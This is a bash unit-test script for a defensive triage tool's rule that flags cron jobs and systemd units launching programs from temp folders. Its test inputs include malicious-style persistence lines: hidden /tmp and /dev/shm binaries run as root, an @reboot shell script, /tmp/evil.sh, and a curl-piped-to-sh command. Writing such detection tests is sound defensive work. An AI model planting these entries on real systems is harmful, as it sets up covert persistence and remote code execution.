#!/usr/bin/env bash
# TATAR Triage Toolkit - temp-folder launch rule unit tests (Linux edition).
#
# The persistence module reports a cron entry or a systemd unit that starts a
# program kept in /tmp, /dev/shm or /var/tmp, or hands such a script to a shell
# or interpreter. A temp path that is only a log file (> /tmp/job.log) or an
# argument (rm -f /tmp/app.pid, ExecStartPre=/bin/mkdir -p /tmp/x) is not a
# launch: both are everyday in real cron jobs and units. tmp_launch_hits is
# pure; it is lifted out of the collector by text, because sourcing
# tatar-linux.sh would run a collection.
#
# Run from the repo root:  bash tests/test-tmp-launch.sh
# Exit code: 0 = all cases passed, 1 = at least one failed.
set -u
HERE="$(cd "$(dirname "$0")" && pwd)"
COLLECTOR="${1:-$HERE/../linux/tatar-linux.sh}"
FN="$(awk '$0 ~ "^tmp_launch_hits\\(\\) \\{" { grab = 1 } grab { print } grab && /^\}/ { exit }' "$COLLECTOR")"
case "$FN" in *"tmp_launch_hits()"*) : ;; *) echo "FAIL  tmp_launch_hits not found in $COLLECTOR"; exit 1 ;; esac
eval "$FN"
echo "Lifted tmp_launch_hits from $(basename "$COLLECTOR")"
echo
pass=0; fail=0
# hit MODE "file:line" EXPECTED(1 reported / 0 not) NAME
hit() {
    local got; got=$(printf '%s\n' "$2" | tmp_launch_hits "$1" | grep -c .)
    if [ "$got" = "$3" ]; then pass=$((pass+1)); printf '  PASS  %s\n' "$4"; else fail=$((fail+1)); printf '  FAIL  %s: expected %s, got %s\n' "$4" "$3" "$got"; fi
}
hit cron '/etc/cron.d/a:* * * * * root /tmp/tatar-lab-cron.sh'               1 'cron.d: program in /tmp'
hit cron '/var/spool/cron/crontabs/u:* * * * * /dev/shm/.x'                    1 'user crontab: program in /dev/shm'
hit cron '/etc/cron.d/b:@reboot root sh /tmp/x.sh'                             1 '@reboot: script handed to sh'
hit cron '/var/spool/cron/crontabs/u:* * * * * cd / && /var/tmp/y'             1 'second command of a chain in /var/tmp'
hit cron '/etc/cron.d/c:* * * * * root bash -c "/tmp/z"'                       1 'bash -c with a quoted temp program'
hit cron '/etc/cron.d/d:* * * * * root nohup python3 -u /tmp/p.py'             1 'nohup python3 with an option, then a temp script'
hit cron '/etc/cron.d/e:* * * * * root curl -s http://x | sh /tmp/k'           1 'pipe into sh running a temp script'
hit cron '/etc/cron.d/f:*/5 * * * * root echo hi > /tmp/atomic.log'            0 'output redirected to /tmp is not a launch'
hit cron '/etc/cron.d/g:0 3 * * * root /usr/bin/backup >> /tmp/b.log 2>&1'     0 'appending a log in /tmp is not a launch'
hit cron '/etc/cron.d/h:* * * * * root rm -f /tmp/app.pid'                     0 'a temp path as an argument is not a launch'
hit cron '/etc/cron.d/i:PATH=/usr/bin:/tmp'                                    0 'a variable line is not a command'
hit cron '/etc/cron.d/j:# * * * * root /tmp/commented'                         0 'a comment is not a command'
hit cron '/etc/crontab:17 * * * * root cd / && run-parts /etc/cron.hourly'     0 'the stock /etc/crontab line'
hit cron '/var/spool/cron/crontabs/u:* * * * * root /tmp/x'                    0 'a user crontab has no user field: root is the program'
hit unit '/etc/systemd/system/a.service:ExecStart=/tmp/tatar-lab-unit'          1 'unit: program in /tmp'
hit unit '/etc/systemd/system/b.service:ExecStart=/bin/sh /tmp/evil.sh'         1 'unit: script handed to sh'
hit unit '/etc/systemd/system/c.service:ExecStart=-@/dev/shm/x x'               1 'unit: prefixes - and @ are dropped'
hit unit '/etc/systemd/system/d.service:ExecStartPost=/usr/bin/python3 -u /var/tmp/a.py' 1 'unit: python3 with an option, then a temp script'
hit unit '/etc/systemd/system/e.service:ExecStart=/bin/touch /tmp/marker'        0 'unit: touch on a temp file is not a launch'
hit unit '/etc/systemd/system/f.service:ExecStartPre=-/bin/mkdir -p /tmp/foo'    0 'unit: mkdir of a temp folder is not a launch'
echo
echo "tmp_launch_hits: $pass passed, $fail failed"
[ "$fail" -eq 0 ]
